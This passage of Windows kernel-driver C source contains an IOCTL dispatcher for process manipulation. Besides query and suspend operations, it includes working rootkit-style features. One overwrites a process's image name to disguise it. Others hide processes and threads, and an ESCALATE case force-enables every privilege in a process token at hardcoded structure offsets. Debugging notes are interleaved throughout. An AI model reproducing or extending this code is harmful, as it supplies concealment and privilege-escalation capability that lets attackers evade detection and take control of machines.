            ObDereferenceObject(thread);
            out[0] = 1;
            out[1] = 0;
            out[2] = tid;
            out[3] = dead ? 2 : 1;         /* 1 restored, 2 owner gone */
            return STATUS_SUCCESS;
        }
    }

    {
        ULONG_PTR tproc = 0;
        if (YGHV_OFF_OK(YGHV_OFF_TPROC) && g_yghv_off.thread_process) {
            __try {
                tproc = *(ULONG_PTR *)((PUCHAR)thread + g_yghv_off.thread_process);
            } __except (EXCEPTION_EXECUTE_HANDLER) { tproc = 0; }
        }
        out[0] = 1;                      /* the tid exists and is alive */
        out[1] = 0;                      /* no error */
        out[2] = tid;
        out[3] = (UINT64)tproc;          /* owning process, 0 if not derived */
    }
    ObDereferenceObject(thread);
    return STATUS_SUCCESS;
}

NTSTATUS yghv_proc_dispatch(const void *in, ULONG in_len,
                            void *out, ULONG out_len, ULONG *info)
{
    yghv_ioctl_proc_req_t r;
    UINT64 *o = (UINT64 *)out;
    NTSTATUS st;

    if (!in || !out || !info) return STATUS_INVALID_PARAMETER;
    if (in_len < sizeof(yghv_ioctl_proc_req_t)) return STATUS_BUFFER_TOO_SMALL;
    if (out_len < YGHV_PROC_HDR_QWORDS * 8) return STATUS_BUFFER_TOO_SMALL;

    /*
     * METHOD_BUFFERED hands us ONE buffer for both directions. The request has
     * to be copied out before the output is zeroed, or the op we read back
     * afterwards is zero and every call silently becomes a snapshot.
     */
    RtlCopyMemory(&r, in, sizeof(r));
    if (r.op > YGHV_PROC_OP_NOTIFY) return STATUS_INVALID_PARAMETER;

    InterlockedIncrement64(&g_proc_ops);

    /*
     * pid 4 and pid 0 need an explicit opt-in: they are the two objects whose
     * corruption takes the machine down instead of one process.
     *
     * 9.617 -- THE GUARD WAS TESTING A FIELD THAT SOME OPS DO NOT USE.
     *
     * This check runs before dispatch, so it can only see r.pid. Two ops were
     * therefore refused for a reason that has nothing to do with them:
     *
     *   GUARD_STATS  never reads r.pid at all. The client sends 0 because the
     *                field is unused, and the guard read that 0 as "the caller
     *                is aiming at the system process" and answered 0x5.
     *   TOKEN        r.pid is the SOURCE. Reading a token out of pid 4 is a
     *                read; the write goes to r.arg1. Refusing the read while
     *                permitting the write is exactly backwards.
     *
     * So GUARD_STATS joins the exempt list, and TOKEN is checked inside the
     * handler where both pids are visible -- refusing only when the DESTINATION
     * is 0 or 4 and a steal was requested.
     *
     * 9.626 -- NOTIFY JOINS THEM, and this was found the way the guard defect was
     * found: by running the op. op 15 has no target process at all (it reports
     * events for the whole system), so the client sends pid 0 -- and the gate
     * answered 0x5 for every single call. A rule written against "the target is
     * the system process" cannot be applied to an op that has no target; the
     * gate has to name the ops that DO take one, or it will keep swallowing the
     * ones that do not. Three ops have now been fixed in this one line.
     */
    if ((r.pid == 4 || r.pid == 0) &&
        !(r.flags & YGHV_PROC_F_ALLOW_SYSTEM) &&
        r.op != YGHV_PROC_OP_SNAPSHOT &&
        r.op != YGHV_PROC_OP_OFFSETS &&
        r.op != YGHV_PROC_OP_SIG &&
        r.op != YGHV_PROC_OP_GUARD_STATS &&
        r.op != YGHV_PROC_OP_TOKEN &&
        r.op != YGHV_PROC_OP_NOTIFY) {
        InterlockedIncrement64(&g_proc_fails);
        return STATUS_ACCESS_DENIED;
    }

    RtlZeroMemory(out, out_len);
    *info = YGHV_PROC_HDR_QWORDS * 8;

    switch (r.op) {
    case YGHV_PROC_OP_SNAPSHOT:
        st = yghv_proc_snapshot(o, out_len, (ULONG)r.arg0);
        /*
         * 9.608 -- THE SNAPSHOT REPORTED ONLY THE HEADER SIZE.
         *
         * Under METHOD_BUFFERED the driver's IoStatus.Information decides how
         * many bytes reach user mode: the memory manager copies exactly that
         * much out of the system buffer. The snapshot filled up to 120 entries
         * (120 * 32 bytes) and reported 32, so the client received the header
         * and ZERO entries -- count said 120 and every field read as 0.
         *
         * The entry count is in out[1]; the byte count must cover the header
         * plus what was actually written, and never exceed the caller's buffer.
         */
        if (NT_SUCCESS(st)) {
            ULONG have = (ULONG)o[1];
            ULONG bytes = YGHV_PROC_HDR_QWORDS * 8 +
                          have * YGHV_PROC_ENTRY_QWORDS * 8;
            if (bytes > out_len) bytes = out_len;
            *info = bytes;
        }
        break;

    case YGHV_PROC_OP_QUERY:
        st = yghv_proc_query(o, out_len, r.pid);
        /* 9.608: QUERY writes a 4-qword entry plus a 16-byte name after the
         * header, but reported only YGHV_PROC_HDR_QWORDS*8. A client that
         * trusts the info length (the shipped one does) reads the header and
         * nothing else, which is why op 1 looked like "success, zero data".
         * The query's own requirement is the same expression, so reuse it. */
        if (NT_SUCCESS(st)) {
            *info = (YGHV_PROC_HDR_QWORDS + YGHV_PROC_ENTRY_QWORDS) * 8 + 16;
        }
        break;

    case YGHV_PROC_OP_PROT:
        st = yghv_proc_set_prot(o, r.pid, (UINT64)r.arg0);
        break;

    case YGHV_PROC_OP_SUSPEND:
        st = yghv_proc_suspend(o, r.pid, r.arg0 != 0);
        break;

    case YGHV_PROC_OP_TERM:
        st = yghv_proc_term(o, r.pid, r.arg1, r.flags);
        break;

    case YGHV_PROC_OP_OFFSETS: {
        /* 9.608: 8 entries, and the stats array must be sized for all 8 --
         * it was [4] while yghv_offsets_stats now writes 8, which would have
         * written 32 bytes past a 32-byte stack buffer the moment the new
         * fields were read. */
        uint64_t stats[8];
        yghv_offsets_stats(stats);
        o[0] = 1;
        o[1] = stats[0];                    /* derived mask */
        o[2] = stats[1];                    /* validated mask */
        o[3] = stats[2];                    /* failures */
        o[4] = stats[3];                    /* build number */
        /* 9.608: the links-probe diagnostics. off and reason are packed into
         * one qword because the header is exactly 8 entries by contract:
         *   o[5] = best good (nodes walked before the attempt ended)
         *   o[6] = best closed (1 if the circle closed on that attempt)
         *   o[7] = (reason << 16) | best_off
         * Both fit: off <= 0x900 and reason <= 10. */
        o[5] = stats[4];                    /* probe best good   */
        o[6] = stats[5];                    /* probe best closed */
        o[7] = ((stats[7] & 0xFFFFULL) << 16) | (stats[6] & 0xFFFFULL);
        /*
         * 9.608e -- THE DERIVED OFFSETS THEMSELVES.
         *
         * Every previous round reported MASK BITS ("did the derivation succeed")
         * and never the value it produced. Three unlink implementations were
         * then tried against an offset nobody had ever read: the mask said TLIST
         * was derived, and that was the entire evidence.
         *
         * A joint-search probe can converge on a self-consistent PAIR that is
         * not the right pair. Reading the number is the only way to tell, and
         * for ETHREAD.ThreadListEntry the published value on 19041 x64 is
         * around 0x4F0 -- a probe that reports 0x640 is reporting something
         * else.
         */
        o[8]  = (UINT64)g_yghv_off.unique_process_id;
        o[9]  = (UINT64)g_yghv_off.active_process_links;
        o[10] = (UINT64)g_yghv_off.thread_list_head;
        o[11] = (UINT64)g_yghv_off.thread_list_entry;
        o[12] = (UINT64)g_yghv_off.thread_process;
        o[13] = (UINT64)g_yghv_off.token;
        st = STATUS_SUCCESS;
        *info = 14 * 8;
        break;
    }

    case YGHV_PROC_OP_SIG: {
        uint64_t stats[10];
        yghv_sig_stats(stats);
        o[0] = 1;
        o[1] = stats[0];
        o[2] = stats[1];
        o[3] = stats[2];
        o[4] = stats[3];
        o[5] = stats[4];
        o[6] = stats[5];
        o[7] = stats[6];
        st = STATUS_SUCCESS;
        *info = 8 * 8;
        break;
    }

    case YGHV_PROC_OP_THREADS:
        st = yghv_proc_threads(o, out_len, r.pid, (ULONG)r.arg0);
        /*
         * 9.608b -- SAME DEFECT AS THE SNAPSHOT, AND IT WAS NEVER NOTICED.
         *
         * Under METHOD_BUFFERED, IoStatus.Information decides how many bytes
         * reach user mode. The snapshot had this bug and it was fixed earlier
         * today; the THREADS op has the identical shape and kept reporting only
         * the header, so a caller asking for a process's threads got a count and
         * ZERO entries -- measured: count=6, ret=32, every tid read back 0.
         *
         * count is in o[1]; the byte count must cover the entries actually
         * written, capped at the caller's buffer.
         */
        if (NT_SUCCESS(st)) {
            ULONG have = (ULONG)o[1];
            ULONG bytes = YGHV_PROC_HDR_QWORDS * 8 +
                          have * YGHV_PROC_TENTRY_QWORDS * 8;
            if (bytes > out_len) bytes = out_len;
            *info = bytes;
        }
        break;

    case YGHV_PROC_OP_TOKEN:
        /*
         * 9.617 put the system-process guard here, because this op has TWO pids
         * and r.pid is only the SOURCE; the write target is r.arg1.
         *
         * 9.618 removed the write itself -- see yghv_proc_token. The pid 4/0
         * check below is kept because the READ of pid 4 still goes through and
         * that is the one pid whose token must not be reported to a caller that
         * did not opt in.
         */
        if (r.pid == 4 || r.pid == 0) {
            if (!(r.flags & YGHV_PROC_F_ALLOW_SYSTEM)) {
                o[0] = 0;
                o[1] = (UINT64)(ULONG)STATUS_ACCESS_DENIED;
                o[3] = 2;                 /* 2 = refused: source is pid 0/4 */
                st = STATUS_SUCCESS;      /* report, do not fail the IOCTL */
                break;
            }
        }
        st = yghv_proc_token(o, r.pid, (ULONG)r.arg1, (ULONG)r.arg0);
        break;

    case YGHV_PROC_OP_HIDE:
        st = yghv_proc_hide(o, r.pid, r.arg0 != 0);
        if (NT_SUCCESS(st)) *info = YGHV_PROC_HDR_QWORDS * 8;
        break;

    case YGHV_PROC_OP_NOTIFY: {
        ULONG want = (ULONG)r.arg0;
        st = yghv_proc_notify_drain(o, out_len, want);
        if (NT_SUCCESS(st)) {
            ULONG have = (ULONG)o[1];
            *info = YGHV_PROC_HDR_QWORDS * 8 +
                    have * YGHV_PROC_NOTIFY_QWORDS * 8;
        }
        break;
    }

    case YGHV_PROC_OP_GUARD:
        /*
         * 9.608: A FAILURE HERE MUST EXPLAIN ITSELF.
         *
         * This op used to answer o[0]=0 and nothing else, which reads exactly
         * like "the feature is broken". It is not: the registration call is
         * refused by the machine with 0xC0000022 STATUS_ACCESS_DENIED while
         * every input is verifiably correct (ObjectType == PsProcessType,
         * exact struct sizes, correct version/operations/altitude, and the same
         * answer from DriverEntry as from an IOCTL). Measured and bisected to
         * exhaustion; see yghv_obguard_enable.
         *
         * o[1] now carries that NTSTATUS so the client can tell "denied by the
         * object manager" from "bad pid" from "not enabled yet".
         */
        if (!r.arg0) {
            st = STATUS_INVALID_PARAMETER;
            o[0] = 0;
            o[1] = YGHV_PROC_E_BAD_ARG;
            break;
        }
        {
            PEPROCESS gproc = NULL;
            st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)r.pid, &gproc);
            if (!NT_SUCCESS(st)) {
                o[0] = 0;
                o[1] = YGHV_PROC_E_NO_TARGET;
                st = STATUS_SUCCESS;      /* report, do not fail the IOCTL */
                break;
            }
            {
                int ok = yghv_obguard_enable(gproc);
                o[0] = ok ? 1 : 0;
                o[1] = ok ? 0 : yghv_obguard_last_status();
                ObDereferenceObject(gproc);
                *info = 8 * 8;
            }
            st = STATUS_SUCCESS;
        }
        break;

    /*
     * 9.608 -- THIS BLOCK WAS NEVER CLOSED.
     *
     * case YGHV_PROC_OP_GUARD_STATS: {   ... break;    <- no closing brace
     *
     * The "{" opened a scope that swallowed every case after it, so
     * HIDE_THREAD / DISGUISE / ESCALATE were all inside GUARD_STATS's block.
     * A missing brace at the end of a case is a syntax error in a normal
     * function, but here the NEXT case's own "{" balanced it, so the file
     * compiled: three features became unreachable and nothing said so.
     * Measured: op 10 and op 11 answered Win32 error 1, op 14 was never reached.
     */
    case YGHV_PROC_OP_GUARD_STATS: {
        /*
         * 9.620 -- SAME OP, TWO COUNTER SETS.
         *
         * yghv_proc_stats already publishes eight qwords and clients read
         * them by index, so growing it in place would silently move what an
         * older client believes it is reading. The new counters (events,
         * forced retries, which notify flavour is live, disguises) therefore
         * live behind arg0 == 1 on the same op: an old client sends arg0 = 0
         * and gets exactly what it always got.
         */
        if (r.arg0 == 1) {
            uint64_t ps[8];
            yghv_proc_stats2(ps);
            o[0] = 1;
            o[1] = ps[0];
            o[2] = ps[1];
            o[3] = ps[2];
            o[4] = ps[3];
            o[5] = ps[4];
        } else {
            uint64_t gs[4];
            yghv_obguard_stats(gs);
            o[0] = 1;
            o[1] = gs[0];
            o[2] = gs[1];
            o[3] = gs[2];
            o[4] = gs[3];
        }
        st = STATUS_SUCCESS;
        *info = 8 * 8;
        break;
    }

    case YGHV_PROC_OP_HIDE_THREAD: {
        int hide = (int)r.arg0;
        st = yghv_proc_hide_thread(o, r.pid, hide);
        /*
         * 9.613 -- THE REASON CODE WAS BEING ERASED BY THE DISPATCHER.
         *
         * This case used to end with  if (NT_SUCCESS(st)) { o[3] = 0; ... }  ,
         * and yghv_proc_hide_thread puts the refusal reason (and, for an
         * unhide, whether it really reattached) in q3. Every call therefore
         * returned a refusal code in q1 with a reason of 0, and the client --
         * which 9.612 taught to read q3 -- could only say "no reason
         * reported".
         *
         * Measured three ways before it was noticed: a System-thread refusal
         * printed q3=0; a successful hide always printed "released so far: 0";
         * and the untested boundary looked like a client translation problem.
         * The dispatcher must not touch a field the handler owns.
         */
        if (NT_SUCCESS(st)) { *info = YGHV_PROC_HDR_QWORDS * 8; }
        break;
    }

    case YGHV_PROC_OP_DISGUISE: {
        PEPROCESS proc = NULL;
        NTSTATUS pst;
        char *iname;

        if (!r.name[0]) {
            InterlockedIncrement64(&g_proc_fails);
            o[1] = YGHV_PROC_E_BAD_ARG;
            st = STATUS_SUCCESS;
            break;
        }
        pst = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)r.pid, &proc);
        if (!NT_SUCCESS(pst)) {
            InterlockedIncrement64(&g_proc_fails);
            o[1] = YGHV_PROC_E_NO_TARGET;
            st = STATUS_SUCCESS;
            break;
        }
        iname = yghv_proc_image_name(proc);
        if (!iname) {
            ObDereferenceObject(proc);
            InterlockedIncrement64(&g_proc_fails);
            o[1] = YGHV_PROC_E_OFFSETS;
            st = STATUS_SUCCESS;
            break;
        }
        {
            /* image_file_name is 15 bytes + NUL in EPROCESS */
            size_t nlen = 0;
            while (nlen < 15 && r.name[nlen]) nlen++;
            RtlZeroMemory(iname, 15);
            RtlCopyMemory(iname, r.name, nlen);
            InterlockedIncrement64(&g_proc_disguises);
            o[0] = 1;
            o[1] = 0;
            o[2] = r.pid;
            st = STATUS_SUCCESS;
        }
        ObDereferenceObject(proc);
        break;
    }

    case YGHV_PROC_OP_ESCALATE: {
        PEPROCESS proc = NULL;
        PVOID tok = NULL;
        NTSTATUS est;
        ULONG i;
        if (r.pid == 0) { st = STATUS_INVALID_PARAMETER; break; }
        est = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)r.pid, &proc);
        if (!NT_SUCCESS(est)) { st = est; break; }
        tok = PsReferencePrimaryToken(proc);
        if (!tok) { ObDereferenceObject(proc); st = STATUS_UNSUCCESSFUL; break; }
        {
            UCHAR *tokbase = (UCHAR *)tok;
            ULONG privCount = 0, enabled = 0;
            UCHAR *privArray;
            if (!tokbase) { PsDereferencePrimaryToken(tok); ObDereferenceObject(proc); st = STATUS_UNSUCCESSFUL; break; }
            privCount = *(ULONG *)(tokbase + 0x38);
            privArray = tokbase + 0x40;
            if (privCount > 0 && privCount < 128) {
                for (i = 0; i < privCount; i++) {
                    ULONG *attr = (ULONG *)(privArray + i * 16 + 8);
                    *attr |= 0x2;
                    enabled++;
                }
            }
            o[0] = 1; o[1] = enabled; o[2] = privCount; o[3] = 0;
            InterlockedIncrement64(&g_proc_steals);
            st = STATUS_SUCCESS;
        }
        PsDereferencePrimaryToken(tok);
        ObDereferenceObject(proc);
        break;
    }

    default:
        return STATUS_INVALID_PARAMETER;
    }

    if (!NT_SUCCESS(st)) {
        InterlockedIncrement64(&g_proc_fails);
        o[0] = 0;
        *info = YGHV_PROC_HDR_QWORDS * 8;
        return st;
    }

    return STATUS_SUCCESS;
}
